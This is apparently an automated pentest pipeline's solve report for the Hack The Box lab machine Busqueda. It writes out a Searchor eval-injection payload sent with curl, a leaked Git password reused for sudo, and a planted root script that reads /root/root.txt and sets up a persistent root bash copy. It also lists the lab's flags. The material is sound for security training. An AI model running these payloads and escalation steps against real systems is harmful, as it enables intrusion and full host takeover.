# Busqueda (HTB machine 537)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T11:26:49Z, IP `10.129.228.217`
- **ArTeX task** 30
- **User flag** `a493fef2a3ff1b2658da2e4752997f34` — accepted
- **Root flag** `ca61e833d684b5cd90f4e53f86d43216` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 122 blobs referencing `10.129.228.217`.
- ArTeX task `30`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Searchor 2.4.0 eval injection in the Searcher Flask app's /search endpoint (query parameter) allows unauthenticated remote command execution as user svc. (finding #56, `rce`)
  - **critical** — User svc can run sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup (password = <redacted> Gitea/Git credential jh1usoih2bkjaspwe92), and … (finding #57, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.228.217 (searcher.htb), port 80/tcp — Werkzeug/2.1.2, Python/3.10.6. (finding #56)
- Interface: POST /search, form fields engine (whitelisted against Engine.__members__) and query (unvalidated, the injection point); optional auto_redirect. (finding #56)
- Component/version: Searchor 2.4.0 (linked in the page footer), imported by the app; app source /var/www/app/app.py (1124 bytes, owned www-data). (finding #56)
- Execution context: user svc (uid/gid 1000), working directory /var/www/app; each request spawns a fresh /usr/local/bin/searchor process (stateless, no session needed). (finding #56)
- Host: Busqueda, 10.129.228.217 (Ubuntu, Linux; sudo 1.9.9, Python 3.10.6, local Gitea 1.18.0+rc1 on 127.0.0.1:3000). (finding #57)
- Account: svc (uid/gid 1000) — same principal reached by the Searchor 2.4.0 eval-injection RCE (finding #56). (finding #57)
- Sudo rule: (root) /usr/bin/python3 /opt/scripts/system-checkup.py * in /etc/sudoers (no drop-ins in /etc/sudoers.d/; only README). (finding #57)
- Vulnerable component: /opt/scripts/system-checkup.py (1903 bytes, mode -rwx--x--x, root:root — executable but not readable/limited by svc, so the flaw was proven behaviourally) and its relative invocation of full-checkup.sh. (finding #57)
- Pre-existing (benign) sibling: /opt/scripts/full-checkup.sh (857 bytes, -rwx--x--x root:root) plus /opt/scripts/.git. (finding #57)
- Credential exposure feeding the exploit: /var/www/app/.git/config holds the remote URL http://cody:jh1usoih2bkjaspwe92@gitea.searcher.htb/cody/Searcher_site.git; the same string is svc's valid sudo password (credential reuse across accounts/services). (finding #57)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #56 (critical, `rce`) — Searchor 2.4.0 eval injection in the Searcher Flask app's /search endpoint (query parameter) allows unauthenticated remote command execution as user svc.**
- **Attack path:** The "Searcher" Flask application on searcher.htb (10.129.228.217:80) passes the user-controlled query form field straight into the Searchor 2.4.0 library, whose search routine eval()s a Python expression built by string formatting. A single unauthenticated POST /search with a crafted query therefore executes arbitrary OS commands on the host as user svc (uid 1000) and returns the command output in the HTTP response body.
- **Reproduction / commands:** (1) Map the vhost (no DNS in the environment) and confirm the app is reachable: echo "10.129.228.217 searcher.htb" >> /etc/hosts curl -s --noproxy '*' -H 'Host: searcher.htb' http://10.129.228.217/ | grep -i searchor # footer contains: Powered by Flask and Searchor 2.4.0 … (2) Confirm injection with a timing oracle (baseline vs. sleep 5; do not add auto_redirect, so the body is returned instead of a 302): for q in "'" "', __import__('os').system('sleep 5')) #"; do curl -s -o /dev/null -w "code=%{http_code} time=%{time_total}\n" --noproxy '*' … (3) Execute a command and read its output. The payload closes Searchor's single-quoted string (x')), makes the whole eval expression evaluate to the command output (and __import__('os').popen(...).read()), and comments out Searchor's trailing .search(...) call (#): curl -s … (4) (Optional) Read application source and its git remote, which leaks the Gitea credential: curl -s --noproxy '*' -H 'Host: searcher.htb' -X POST http://10.129.228.217/search \ Notes: engine must be a valid member of Engine.__members__ (e.g. Google), otherwise the app …

**Finding #57 (critical, `privilege_escalation`) — User svc can run sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup (password = <redacted> Gitea/Git credential jh1usoih2bkjaspwe92), and 'full-checkup' executes …**
- **Attack path:** The local user svc on Busqueda (10.129.228.217, Ubuntu, sudo 1.9.9) is granted sudo for /usr/bin/python3 /opt/scripts/system-checkup.py *; the script's full-checkup mode executes ./full-checkup.sh relative to the caller's current working directory, so a full-checkup.sh planted in any directory svc can write to (/tmp) is executed as root, yielding full root compromise.
- **Reproduction / commands:** (1) Obtain a shell as svc. In this engagement it came from the Searchor RCE on http://10.129.228.217/search (engine=Google, query=x') and __import__('os').popen('<cmd>').read()#), see finding #56. Resulting identity: uid=1000(svc) gid=1000(svc) groups=1000(svc) (step … (2) Read the leaked credential from the web app's Git config (readable as the app user): /var/www/app/.git/config → url = http://cody:jh1usoih2bkjaspwe92@gitea.searcher.htb/cody/Searcher_site.git (step 14619). (3) Enumerate the sudo rule with that password: <redacted> 'jh1usoih2bkjaspwe92' | sudo -S -k -l → User svc may run the following commands on busqueda: (root) /usr/bin/python3 /opt/scripts/system-checkup.py * (step 14702). (4) Plant a malicious full-checkup.sh in a directory svc controls and run full-checkup from that same directory: printf '#!/bin/bash\nid > /tmp/who.txt\ncat /root/root.txt > /tmp/rootflag.txt\nchmod 644 /tmp/rootflag.txt /tmp/who.txt\ncp /bin/bash /tmp/rootbash && chmod …

### Privilege escalation

- **Finding #57 (critical) — User svc can run sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup (password = <redacted> Gitea/Git credential jh1usoih2bkjaspwe92) …:** The local user svc on Busqueda (10.129.228.217, Ubuntu, sudo 1.9.9) is granted sudo for /usr/bin/python3 /opt/scripts/system-checkup.py *; the script's full-checkup mode executes ./full-checkup.sh relative to the caller's current working directory, so a full-checkup.sh planted in any directory svc can write to (/tmp) is executed as root, yielding full root compromise.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 537).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=30` has status `done`, completed `2026-11-26T11:38:22.792756+00:00`.
- Findings recorded for this task: 2 (finding IDs #56, #57).
- Measured impact recorded in finding reports: #56: Executed live against the target: Timing oracle: baseline query=' returned HTTP 200 in 0.316 s; the same request with query=', __import__('os').system('sleep 5')) # returned HTTP 200 in 5.379 s (2 of 2 payload variants behaved exactly as predicted, a ~5.1x delay). Output … | #57: Root obtained and proven: payload output uid=0(root) gid=0(root) groups=0(root) (step 14707) — 1 of 1 attempts succeeded, no failures. Root flag extracted: /tmp/rootflag.txt contained <hex omitted> (root.txt), readable by svc after the run. Persistence primitive established …

### Source references

- Queue entry: `notes/queue.json` (id 537, slug `busqueda-537`, state `solved`, retired `true`).
- Task record: `data/tasks/30/` (21 files; task name `HTB Busqueda (10.129.228.217)`).
- Local ARTEX task DB findings: #56, #57.
- Captured transcripts: `data/transcripts/conv-57.jsonl`, `data/transcripts/conv-58.jsonl`, `data/transcripts/exp30-planner.jsonl`, `data/transcripts/exp30-worker-i407.jsonl`, `data/transcripts/exp30-worker-i413.jsonl`, `data/transcripts/exp30-worker-i415.jsonl`, `data/transcripts/exp30-worker-i417.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 122 blobs referencing `10.129.228.217`.
- Historical ARTEX run log: `.work/logs/box-537.log` (main checkout).
